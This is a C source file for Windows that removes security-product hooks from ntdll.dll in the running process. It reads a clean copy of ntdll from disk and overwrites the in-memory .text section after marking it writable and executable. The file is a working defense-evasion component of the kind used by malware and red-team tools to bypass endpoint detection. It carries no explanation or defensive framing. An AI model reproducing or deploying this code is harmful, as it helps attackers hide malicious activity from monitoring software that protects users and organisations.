#include <stdio.h>
#include <windows.h>
#include <psapi.h>
#include "native.h"

int main()
{
    // Get Handle to process
    HANDLE hProc = GetCurrentProcess();
    HMODULE hNTDLL = GetModuleHandleA("ntdll.dll");

    if (hNTDLL == NULL) { printf("[x] GetModuleHandleA failed, err -> %d\n", GetLastError());return 1; }

    // Get ntdll base address
    MODULEINFO mod_info = { 0 };
    if ( !GetModuleInformation(hProc, hNTDLL, &mod_info, sizeof(MODULEINFO)) ) 
    {
        printf("[x] GetModuleInformation failed, err -> %d\n",GetLastError());
        return 1;
    }
    LPVOID ntdllBaseAddress = (LPVOID)mod_info.lpBaseOfDll;

    // Open ntdll.dll from disk
    HANDLE hNTDLLFile = CreateFileA("C:\\windows\\system32\\ntdll.dll",
                        GENERIC_READ,
                        FILE_SHARE_READ, 
                        NULL, 
                        OPEN_EXISTING, 
                        0, 
                        NULL);
    if (!hNTDLLFile) { printf("[x] CreateFileA failed, err -> %d\n", GetLastError());return 1; }

    //PAGE_READONLY -> the mapped memory will be read-only
    //SEC_IMAGE -> treat the file as pe/dll.
    HANDLE hNTDLLMapping = CreateFileMapping(hNTDLLFile, NULL, PAGE_READONLY | SEC_IMAGE, 0, 0, NULL);
    if (hNTDLLMapping == NULL) { printf("[x] CreateFileMapping Failed, ERR -> %d", GetLastError()); return 1; }
    
    LPVOID ntdllMappingAddress = MapViewOfFile(hNTDLLMapping,FILE_MAP_READ,0,0,0);
    if (ntdllMappingAddress == NULL) { printf("[x] MapViewOfFile Failed, ERR -> %d", GetLastError()); return 1; }


    // Get .text section from hooked ntdll
    PIMAGE_DOS_HEADER hookedDosHeader = (PIMAGE_DOS_HEADER)ntdllBaseAddress;
    PIMAGE_NT_HEADERS hookedNtHeader = (PIMAGE_NT_HEADERS)( (DWORD_PTR)ntdllBaseAddress + hookedDosHeader->e_lfanew );

    // iterate over ntdll
    for (WORD i = 0; i < hookedNtHeader->FileHeader.NumberOfSections; i++) {
        PIMAGE_SECTION_HEADER hookedSectionHeader = (PIMAGE_SECTION_HEADER)
            ((DWORD_PTR)IMAGE_FIRST_SECTION(hookedNtHeader) + ((DWORD_PTR)IMAGE_SIZEOF_SECTION_HEADER * i));
        
        if ( !strcmp((char *) hookedSectionHeader->Name, (char *) ".text")) {
            DWORD OldProtection = 0;
            
            // add the write permissions to .text section 
            BOOL bIsProtected = VirtualProtect( (LPVOID) ( (DWORD_PTR)ntdllBaseAddress + (DWORD_PTR)hookedSectionHeader->VirtualAddress),
                                                            hookedSectionHeader->Misc.VirtualSize,
                                                            PAGE_EXECUTE_READWRITE,
                                                            &OldProtection);
            
            //overwrite hooked functions with fresh functions from ntdll
            memcpy((LPVOID)((DWORD_PTR)ntdllBaseAddress+(DWORD_PTR) hookedSectionHeader->VirtualAddress),(LPVOID)((DWORD_PTR)ntdllMappingAddress+(DWORD_PTR) hookedSectionHeader->VirtualAddress),hookedSectionHeader->Misc.VirtualSize);
            
            // add the write permissions to .text section 
            bIsProtected = VirtualProtect( (LPVOID)((DWORD_PTR)ntdllBaseAddress + (DWORD_PTR)hookedSectionHeader->VirtualAddress), 
                                            hookedSectionHeader->Misc.VirtualSize,
                                            OldProtection,
                                            &OldProtection);
        }

    }
    system("pause");
    return 0;
}

